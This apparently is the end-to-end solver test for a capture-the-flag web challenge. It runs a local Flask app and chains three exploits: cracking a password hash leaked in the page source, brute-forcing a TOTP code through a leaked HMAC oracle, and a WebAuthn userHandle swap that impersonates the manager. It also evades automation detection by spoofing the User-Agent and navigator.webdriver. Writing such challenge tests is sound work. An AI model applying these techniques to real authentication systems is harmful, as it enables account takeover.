#!/usr/bin/env python3
"""End-to-end test for KTORM SLA Café.

Spins up the Flask app in-process, drives a real Chromium instance via
Playwright with a CDP virtual WebAuthn authenticator (a *real* ES256
credential is generated and a *real* signature is produced -- nothing
here is mocked at the crypto layer), registers a passkey as the player's
own `barista` identity, gets a legitimate assertion, tampers with
`response.userHandle` to point at the manager's derived handle, submits
it, and confirms `/flag` now returns the real flag.

Run:
    pip install playwright flask fido2 itsdangerous pyotp requests
    playwright install chromium
    python3 tests/test_e2e_full_chain.py
"""
import base64
import hashlib
import hmac
import os
import re
import sys
import threading
import time

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

import requests
from werkzeug.serving import make_server

from playwright.sync_api import sync_playwright

from app import create_app, config as C

HOST = "localhost"
PORT = 5099
BASE_URL = f"http://{HOST}:{PORT}"


class ServerThread(threading.Thread):
    def __init__(self, app):
        super().__init__(daemon=True)
        self.srv = make_server(HOST, PORT, app)

    def run(self):
        self.srv.serve_forever()

    def stop(self):
        self.srv.shutdown()


def solve_stage1(session: requests.Session):
    r = session.get(f"{BASE_URL}/login")
    m = re.search(r'pwHash:\s*"([0-9a-f]{64})"', r.text)
    assert m, "pwHash not found in /login page source"
    leaked_hash = m.group(1)
    assert leaked_hash == C.EMPLOYEE_PASSWORD_SHA256

    # "CrackStation-style" crack: try the known-weak candidate list.
    for candidate in ["password", "123456", "northpole123", "admin123"]:
        if hashlib.sha256(candidate.encode()).hexdigest() == leaked_hash:
            password = candidate
            break
    else:
        raise AssertionError("failed to crack password hash")

    r = session.post(f"{BASE_URL}/api/login", json={"username": "barista", "password": password})
    assert r.json()["success"], r.text
    print("[+] Stage 1 solved (password cracked from leaked hash):", password)


def solve_stage2(session: requests.Session):
    r = session.get(f"{BASE_URL}/static/js/oracle-debug.js")
    m = re.search(r'ORACLE_KEY\s*=\s*"([^"]+)"', r.text)
    assert m, "ORACLE_KEY not found"
    oracle_key = m.group(1)
    assert oracle_key == C.ORACLE_KEY

    r = session.post(f"{BASE_URL}/api/something-you-have-verify?debug=1", json={"code": "000000"})
    leak = r.json()["debug"]["hmac_leak"]

    found = None
    for i in range(1_000_000):
        cand = f"{i:06d}"
        if hmac.new(oracle_key.encode(), cand.encode(), hashlib.sha256).hexdigest() == leak:
            found = cand
            break
    assert found, "brute force failed to recover TOTP code"

    r = session.post(f"{BASE_URL}/api/something-you-have-verify", json={"code": found})
    assert r.json()["success"], r.text
    print("[+] Stage 2 solved (HMAC oracle brute-forced):", found)


def manager_handle_b64url() -> str:
    h = hashlib.sha1(C.MANAGER_USERNAME.encode()).digest()
    return base64.urlsafe_b64encode(h).rstrip(b"=").decode()


def solve_stage3_with_browser(cookie_value: str):
    with sync_playwright() as p:
        browser = p.chromium.launch(headless=True)
        # The app resets a session's progress when it sees either signal of
        # automation (app/botcheck.py): a User-Agent containing
        # "HeadlessChrome" (Playwright/Puppeteer's headless default), or
        # navigator.webdriver === true (set by Selenium/Playwright/Puppeteer
        # regardless of headless mode). Both are one-line evasions a
        # knowledgeable solver applies once they notice; neither defeats the
        # challenge's actual security boundary -- just the soft
        # anti-trivial-automation friction layered on top of it.
        context = browser.new_context(
            base_url=BASE_URL,
            user_agent="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
                       "(KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36",
        )
        context.add_init_script(
            "Object.defineProperty(navigator, 'webdriver', {get: () => false});"
        )
        context.add_cookies([{
            "name": C.SESSION_COOKIE_NAME,
            "value": cookie_value,
            "domain": HOST,
            "path": "/",
        }])
        page = context.new_page()
        cdp = context.new_cdp_session(page)
        cdp.send("WebAuthn.enable")
        authenticator = cdp.send("WebAuthn.addVirtualAuthenticator", {
            "options": {
                "protocol": "ctap2",
                "transport": "internal",
                "hasResidentKey": True,
                "hasUserVerification": True,
                "isUserVerified": True,
                "automaticPresenceSimulation": True,
            }
        })["authenticatorId"]

        # --- Register a REAL ES256 credential as our own identity ---
        page.goto(f"{BASE_URL}/passkey/register")
        page.click("#register-btn")
        page.wait_for_selector("#result:has-text('registered')", timeout=10000)
        print("[+] Stage 3a: real ES256 passkey registered via virtual authenticator.")

        creds = cdp.send("WebAuthn.getCredentials", {"authenticatorId": authenticator})["credentials"]
        assert len(creds) == 1

        # --- Get a legitimate assertion, then exploit userHandle client-side ---
        page.goto(f"{BASE_URL}/passkey/auth")
        exploit_result = page.evaluate(
            """
            async (managerHandle) => {
                const optRes = await fetch('/api/webauthn/auth/options', { method: 'POST' });
                const optJson = await optRes.json();
                const publicKey = optJson.publicKey;

                function b64urlToBuffer(b64url) {
                    const pad = '='.repeat((4 - (b64url.length % 4)) % 4);
                    const base64 = (b64url + pad).replace(/-/g, '+').replace(/_/g, '/');
                    const raw = atob(base64);
                    const buf = new Uint8Array(raw.length);
                    for (let i = 0; i < raw.length; i++) buf[i] = raw.charCodeAt(i);
                    return buf.buffer;
                }
                function bufferToB64url(buf) {
                    const bytes = new Uint8Array(buf);
                    let str = '';
                    for (const b of bytes) str += String.fromCharCode(b);
                    return btoa(str).replace(/\\+/g, '-').replace(/\\//g, '_').replace(/=+$/, '');
                }

                publicKey.challenge = b64urlToBuffer(publicKey.challenge);
                if (publicKey.allowCredentials) {
                    publicKey.allowCredentials = publicKey.allowCredentials.map(
                        c => ({...c, id: b64urlToBuffer(c.id)})
                    );
                }

                // REAL signature, from the REAL credential we just registered.
                const credential = await navigator.credentials.get({ publicKey });

                const payload = {
                    id: credential.id,
                    rawId: bufferToB64url(credential.rawId),
                    type: credential.type,
                    response: {
                        clientDataJSON: bufferToB64url(credential.response.clientDataJSON),
                        authenticatorData: bufferToB64url(credential.response.authenticatorData),
                        signature: bufferToB64url(credential.response.signature),
                        // THE EXPLOIT: swap our own userHandle for the manager's.
                        userHandle: managerHandle,
                    },
                    clientExtensionResults: {},
                };

                const verifyRes = await fetch('/api/webauthn/auth/verify', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(payload),
                });
                return await verifyRes.json();
            }
            """,
            manager_handle_b64url(),
        )
        print("[+] Stage 3b: userHandle-confusion exploit response:", exploit_result)
        assert exploit_result["success"] is True
        assert exploit_result["identity"] == C.MANAGER_USERNAME

        flag_response = page.evaluate("async () => { const r = await fetch('/flag'); return r.json(); }")
        browser.close()
        return flag_response


def main():
    app = create_app()
    server = ServerThread(app)
    server.start()
    time.sleep(0.5)

    try:
        session = requests.Session()
        # See the comment in solve_stage3_with_browser about navigator.webdriver
        # -- same idea here, but for the plain HTTP client used in stages 1-2.
        session.headers.update({
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
                           "(KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36"
        })
        solve_stage1(session)
        solve_stage2(session)

        cookie = session.cookies.get(C.SESSION_COOKIE_NAME)
        assert cookie, "no session cookie set after stage 1/2"

        flag_response = solve_stage3_with_browser(cookie)
        print("[+] /flag response:", flag_response)
        assert flag_response["flag"] == C.FLAG, flag_response
        print("\n[SUCCESS] Full chain exploited end-to-end. Flag:", flag_response["flag"])
    finally:
        server.stop()


if __name__ == "__main__":
    main()
